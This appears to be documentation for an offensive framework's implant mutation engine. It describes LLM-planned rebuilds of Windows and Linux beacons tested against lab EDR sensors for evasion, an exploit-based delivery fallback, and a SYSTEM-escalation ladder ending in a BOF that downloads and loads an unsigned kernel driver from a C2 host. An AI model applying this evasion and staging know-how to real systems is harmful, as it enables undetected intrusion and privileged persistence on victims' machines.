# Beacon mutation engine and Blister post-exploitation

Sandboxed Windows `beacon` and Linux `blacksandbeacon` (BlackWraith v4)
mutation recipes, EDR oracle evaluation and the Blister kernel-driver loader
used by the Windows foothold loop.

## Components

| Component | Purpose |
|---|---|
| `modules/beacon_mutation/recipes.py` | YAML recipe schema (`target: beacon|blacksandbeacon`), validation, deterministic randomization and unified-diff patch guard. |
| `modules/beacon_mutation/sandbox.py` | Copies the Windows beacon source into `sessions/beacon_mutations/work/`, applies recipes and compiles candidates. |
| `modules/beacon_mutation/sandbox_linux.py` | Copies the BlackSandBeacon source, writes the C2-aligned config, injects the build nonce and builds the v4 BlackWraith compile-on-victim candidate. |
| `modules/beacon_mutation/service.py` | `MutationEngine`, report storage, promotion to `sessions/beacon_mutations/profiles/` and the optional Windows handoff fallback. |
| `modules/beacon_mutation/oracle.py` | Lab oracle orchestration for Windows and Linux Docker gyms: mandatory positive control, telemetry liveness, four-state detection delta, dwell, ground truth, fail-closed acceptance and post-foothold `beacon_loop`. |
| `modules/beacon_mutation/detection.py` | Pure alert/telemetry parsing and baseline-delta classification. |
| `modules/beacon_mutation/matrix.py` | Matrix row schema, report normalization, per-configuration summary, promotion gate and Markdown rendering. |
| `modules/edr_targets.py` | WinBox, AD training lab and Linux Docker gym machine discovery plus guest execution/upload. |
| `modules/c2_relay.py` | Transparent TCP forwarders when the configured C2 bind address is not reachable from the target. |
| `modules/blister_support.py` | Blister driver staging, logical command matching and materialization of `bof:`/`blister:` commands. |
| `cli/commands/beacon_mutation.py` | `beacon_mutate` shell command set. |
| `config/beacon_mutations/*.yaml` | Versioned seed recipes for both targets. |

The engine never edits `external/.exploit/beacon`,
`external/.exploit/blacksandbeacon`, `lazyaddons/beacon.yaml`,
`lazyaddons/blacksandbeacon.yaml` or `payload.json` in place. Candidates are
built only under `sessions/beacon_mutations/work/`. Promoted winners are
stored under `sessions/beacon_mutations/profiles/`; evaluation reports from
`sessions/beacon_mutations/reports/` are JSONL audit records.

## Commands

```text
beacon_mutate status
beacon_mutate seeds
beacon_mutate profiles
beacon_mutate show <recipe_id>
beacon_mutate export <recipe_id> [destination]
beacon_mutate remove <recipe_id>
beacon_mutate matrix [run_id] [--summary] [--markdown] [--published]
beacon_mutate run [recipe_id] [--edr NAME] [--candidates N]
                 [--machine NAME] [--target IP]
```

`--summary` groups rows by technique, sensor, version, policy, cloud
connectivity, platform and runtime, reporting `attempts` and
`time_to_evasion_s`. `--markdown` emits a coverage table; `--published`
keeps only rows that pass the promotion gate (oracle class, lab scope,
positive control, live telemetry, captured configuration and clean-checkin
evidence where applicable). All outputs carry the lab-only scope notice and
the mutation-boundary caveats below.

`beacon_mutate run` resolves a Windows gym machine (WinBox, AD training lab or
Windows target by IP) or a Linux Docker gym machine from the recipe/EDR
platform, verifies the selected EDR profile when present, launches each
candidate, waits for a real beacon check-in and then runs the post-foothold
`beacon_loop` with the candidate platform. This measurement loop explicitly
disables the optional Mr Hyde campaign-hider install so a persistent rootkit
cannot hide or contaminate later candidates in the same lab run. `beacon_loop`
Linux commands that produce no stdout (for example `curl -o`) are accepted by
the C2 as valid reports rather than blocking the queue.

## Recipe and acceptance contract

Seed recipes use `schema: lazyown.beacon-mutation/v1` and
`target: beacon` (default, Windows) or `target: blacksandbeacon` (Linux
BlackSandBeacon/BlackWraith; aliases `bsb` and `blackwraith` are accepted). A
recipe can override allowlisted build parameters, build environment variables
and unified diff patches. Patch targets are confined to the sandbox and must
include the SHA-256 of the unpatched source file.

Windows recipes accept `anti_analysis`, sleep/jitter, user agent, obfuscation,
XOR key and output name. Linux recipes accept `binary_name`, sleep/jitter,
user agent, `masq`, `compile_on_victim`, `self_delete`, `anti_debug`,
`wipe_env` and `seal_state`; the sandbox writes those into the
`stealth`/`timing`/`c2` sections of the Linux runtime config. With
`randomize: true` each candidate derives a fresh seed, compile-time nonce,
sleep/jitter and client suffix from that seed. The seed and hashes are written
to the report so a winning artifact can be reproduced.

A candidate is accepted only when all gates pass:

1. Static prefilter (`StaticPrefilter`) accepts the built artifact (Windows
   PE/config or Linux ELF/config).
2. The configured gym machine and EDR target resolve and verify for the
   matching platform, including telemetry pipeline liveness. `verify_cmd`
   checks the service; `telemetry_health_cmd` plus
   `telemetry_health_patterns` checks rules, publishers, probes or manager
   connectivity. A `RUNNING` agent with dead telemetry fails closed.
3. The mandatory positive control is observed by the EDR. The built-in
   canary writes the harmless EICAR file and launches a child process; a
   profile can override it with `canary_cmd`, `canary_patterns`,
   `canary_mode: detect|telemetry` and `canary_cleanup_cmd`. A silent canary
   gives verdict `inconclusive`, never `clean`.
4. The candidate detection delta carries verified raw telemetry and is
   classified as `blocked`, `alerted`, `telemetry_only` or `absent`.
   Missing, empty, unavailable or permission-denied queries fail closed as
   `inconclusive`; absence of alerts alone is not evidence of absence of
   detection.
5. An independent ground truth sensor (`ground_truth_cmd` /
   `ground_truth_patterns` or payload `loop_windows_mutation_ground_truth_cmd`)
   observes the same execution when configured. If the ground truth sensor
   is silent the verdict is `test_failed`: the test failed, not the EDR.
6. The beacon checks in from the target (`checkin`).
7. The post-foothold `beacon_loop` runs and records the expected escalation
   sequence for the candidate platform.

The oracle waits a configurable dwell window before collecting the post-run
detection evidence (`loop_windows_mutation_dwell_sec`, default 20 seconds;
payload alias `mutation_dwell_sec`). WinBox snapshot/restore is per candidate
by default; set `loop_windows_mutation_snapshot: false` in `payload.json` to
opt out explicitly. On transports without snapshot support the oracle logs
the limitation and still applies the baseline/current delta and fail-closed
evidence gates.

Every decision stores a `matrix` row with technique, sensor, platform,
version, policy, cloud connectivity, runtime, `measured_at`,
`measurement_class`, `oracle_scope`, state, verdict, telemetry, canary and
ground-truth evidence plus provenance (`run_id`, `candidate_id`,
`attempt_index`, `recipe_id`, `seed`, `change_surfaces`, `build_metadata`,
`recipe_fingerprint`, `series_id`, `observation_id`,
`parent_observation_id`, `sensor_signature`). `beacon_mutate matrix [run_id]` prints the rows
from stored reports; legacy reports without the new fields default to
`measurement_class=catalogue` and are never promotable.

A reported clean verdict is valid only for that sensor/version/policy/cloud
and runtime configuration; it is not a general claim outside the recorded
matrix.

## What mutation does not change

Artifact mutation changes hashes, build nonce, XOR keys, jitter and build
environment. Four boundaries remain and are attached to every matrix output
as caveats:

1. **Technique-invariant detections.** Process-chain, memory and behavioural
   rules do not depend on the mutated bytes. In the WhiteWraith validation,
   `sigma:ww_compile_on_victim` matched all four profiles and the YARA rules
   `WW_CVM_Module` / `WW_InMemory_ELF_WW` matched by technique. A behavior
   detection stays `alerted`/`blocked`/`telemetry_only`; mutating the
   artifact cannot turn it into a clean row. Profiles or recipes may declare
   `matrix.detection_surface` (`artifact_static`, `process_behavior`,
   `memory`, `network`); the oracle records it, defaulting to `unknown`
   instead of guessing.
2. **The oracle lives in the lab.** `oracle_scope=lab_only` means the
   candidate had detection feedback from the controlled gym. In a real
   operation there is no such feedback; "retry until clean" is only measured
   where the operator controls the defender.
3. **Telemetry is recorded even without an alert.** `telemetry_only` and
   `absent` rows exist because raw telemetry is retained (`telemetry_recorded`)
   and can be searched later. Mutation protects future builds, not activity
   already recorded. Network encryption hides payloads, not timing and
   metadata.
4. **Lineage clusters are not independent samples.** Observations sharing
   `recipe_fingerprint` and `sensor_signature` belong to one series
   (`series_id`); judge longevity from the cluster and its parent links,
   never from a single row.

## Instrumentation and planner hygiene

`modules/beacon_mutation/surfaces.py` assigns every recipe knob to one or more
detection surfaces (`artifact_static`, `process_behavior`, `memory`,
`network`). When the selected EDR profile declares `matrix.detection_surface`,
the LLM mutation planner rejects a proposal whose knobs cannot change that
surface and logs the skip; the baseline seed still runs. Candidate rows carry
`change_surfaces`.

LLM proposals are schema-validated before any build. A malformed reply or a
target/surface mismatch is retried with the validation error in the prompt
(`MutationEngine(llm_retries=...)`, default one retry) instead of ending the
budget silently. Linux builds record `build_metadata` in each report row:
`make`/compiler versions, toolchain and source revisions, and effective build
flags. `beacon_loop` grades output with command-specific evidence predicates
(`modules/beacon_loop.py::record_evidence`) and stores matching evidence in
the loop report; `loop_leases` claims carry fencing tokens so a stale worker
cannot heartbeat or settle a newer claim.

## Network and EDR target handling

When the payload C2 bind address is on a different subnet than the route
from the target to the operator host, `prepare_payload_for_machine` starts
transparent TCP forwarders for the C2 and HTTP stage ports and builds the
candidate using the reachable interface address. The C2 and gym are not
restarted.

Windows machine execution uses WinBox guest-agent arguments or WinRM.
PowerShell detection and launch commands use `-EncodedCommand` so pipelines
keep quoting semantics under WinBox. WinRM uploads use `nxc`/`netexec`
`--put-file`; WinBox uploads use VirtIO-FS. Linux Docker gym support uploads
the ELF and runtime config to `/tmp`, launches with `BSB_CONFIG`, and cleans
up by PID file; see [`edrs/README.md`](../edrs/README.md) and the Falco live
diagnostic in [`docs/edr-coverage-matrix.md`](edr-coverage-matrix.md).

## Handoff fallback

`_deliver_windows_beacon` tries the normal Windows delivery stages in order:
CompressLoader, CVE-2022-22077, `beacon.exe` and finally the mutation
engine. The last stage is opt-in:

```json
{
  "loop_windows_mutation_fallback": true
}
```

The flag is also exposed in the orchestrator configuration UI at the top of
the Windows handoff section. When enabled and earlier stages fail to produce
a live check-in, `run_windows_mutation_fallback` runs the engine and delivers
a promoted candidate. If the mutation stage also fails, the handoff logs
`compressloader, CVE-2022-22077, beacon.exe and mutation all failed to
produce a beacon check-in; beacon_loop NOT started`.

The handoff worker now passes the resolved platform to
`BeaconLoopConfig`, so a Windows check-in enters the Windows branch even when
the target OS was inferred from `sessions/os.json` rather than a shell
platform tag.

## Blister sequence in `beacon_loop`

For Windows beacons, the privilege-escalation ladder is:

1. `bof:probofs_sudo` - token impersonation to SYSTEM and proof output.
2. After a record containing the materialized `probofs_sudo` command and
   result, `blister:load` - run the `blister_loader` BOF.

The sequence is enforced in both `playbook_ladder` and `heuristic_plan`.
Logical commands are matched through `modules.blister_support.logical_command_seen`
so already materialized URLs are not queued twice. Before queuing,
`materialize_command` stages the driver and BOF and renders target-reachable
URLs:

- `bof:https://<reachable-host>:<c2-port>/bof/probofs_sudo`
- `bof:https://<reachable-host>:<c2-port>/bof/blister_loader http://<reachable-host>:<http-port>/bof/blister.sys,blister`

`blister.sys` is copied to `sessions/temp_uploads/bofs/blister.sys` and
`blister.sys` is included in `IMPLANT_STAGE_FILES` so a restarted C2 serves
the stage route. The default runtime path used by the BOF is
`/bof/blister.sys`; the `/s/blister.sys` stage route also works after the C2
restarts.

### Blister artifacts

- Driver source and cross-build script: `external/.exploit/blister/`
  (`BLISTER_SYS` can point to an alternate compiled driver).
- Loader BOF declaration: `bofs/blister_loader.yaml`.
- Loader source/build tree: `external/.exploit/beacon/bof/blister_loader/`.
- Default driver output: `external/.exploit/blister/blister.sys`.

The loader BOF modes are `load` (default), `status`, `stop` and `unload`.
In `load` mode it downloads the base64 driver, decodes it to a temporary
kernel service file, creates the `blister` service and calls `StartServiceA`.

Driver loading has one lab prerequisite: the Windows gym must allow the
unsigned driver. On WinBox with Secure Boot enabled and `testsigning`
disabled, `StartServiceA` fails with error `577`
(`ERROR_INVALID_IMAGE_HASH`). The BOF still runs and reports the failure;
enable `testsigning` and reboot, disable Secure Boot or sign the driver to
load it.

Verified lab sequence: a real accepted mutation run queued
`bof:probofs_sudo` then `blister:load`; the BOF ran and reported the
`577` driver-load result while the beacon loop continued and recorded both
commands.

## Oracle profile metadata

Each `edrs/<name>.yaml` can declare the fields the oracle needs without any
code change:

- `version`, `policy`, `cloud_connectivity`: configuration identity recorded
  in every matrix row.
- `detect_cmd` / `detect_patterns` and `block_patterns`: alert and prevention
  query surface.
- `telemetry_cmd` / `telemetry_patterns`: raw event query, separate from
  alerts, used to distinguish `telemetry_only` from `absent`.
- `telemetry_health_cmd` / `telemetry_health_patterns`: pipeline liveness
  proof (rules loaded, publisher active, probe attached or manager connected).
- `canary_cmd`, `canary_patterns`, `canary_mode` (`detect` or `telemetry`),
  `canary_cleanup_cmd`: positive-control contract.
- `ground_truth_cmd` / `ground_truth_patterns`: independent second sensor;
  payload `loop_windows_mutation_ground_truth_cmd` overrides it.
- `rules`: documented rule set expected for repeatable coverage.
- Optional `matrix.detection_surface`: one of `artifact_static`,
  `process_behavior`, `memory` or `network`; recorded verbatim, otherwise
  `unknown`.
- `measurement_class`: defaults to `catalogue`; only completed oracle rows
  become `oracle_measured`.

The matrix is `technique x sensor x version x policy x cloud_connectivity x
runtime`, with `state`, `verdict`, telemetry, canary, ground-truth evidence,
timestamp and promotion gates on each row.

## Related docs and tests

- [`docs/windows-handoff.md`](windows-handoff.md)
- [`docs/whitewraith-edr-lab.md`](whitewraith-edr-lab.md)
- [`edrs/README.md`](../edrs/README.md)
- [`modules/beacon_mutation/README.md`](../modules/beacon_mutation/README.md)
- `tests/test_beacon_mutation.py`
- `tests/test_blister_support.py`
- `tests/test_edr_targets.py`
- `tests/test_edr_catalog.py`
- `tests/test_lazy_handoff.py`


## Lineage, priors and field dwell hardening

- v1 rows without `series_id` derive lineage fields instead of collapsing into
  one empty-series bucket; `recipe_mapping_digest` is shared by
  `BeaconMutationRecipe.digest` and `longevity.recipe_fingerprint`, with v1
  legacy fingerprints backfilled in `lineage_clusters` when a mapping/digest
  is observed.
- Priors are sensor-isolated: `prompt_hint` requires a non-empty sensor and
  excludes the `unknown` bucket; rankings use Beta lower confidence bounds
  (1/1 does not outrank 19/30), hint keys drop the `sensor::` prefix and
  truncation keeps whole lines. `MutationEngine` caches matrix rows once per
  run.
- Field success is gated by `sensor_priors.dwell_clean`: a deployment only
  records `success=True` when post-dwell EDR telemetry is verified clean;
  early alerts record failure and unavailable telemetry defers the
  observation.
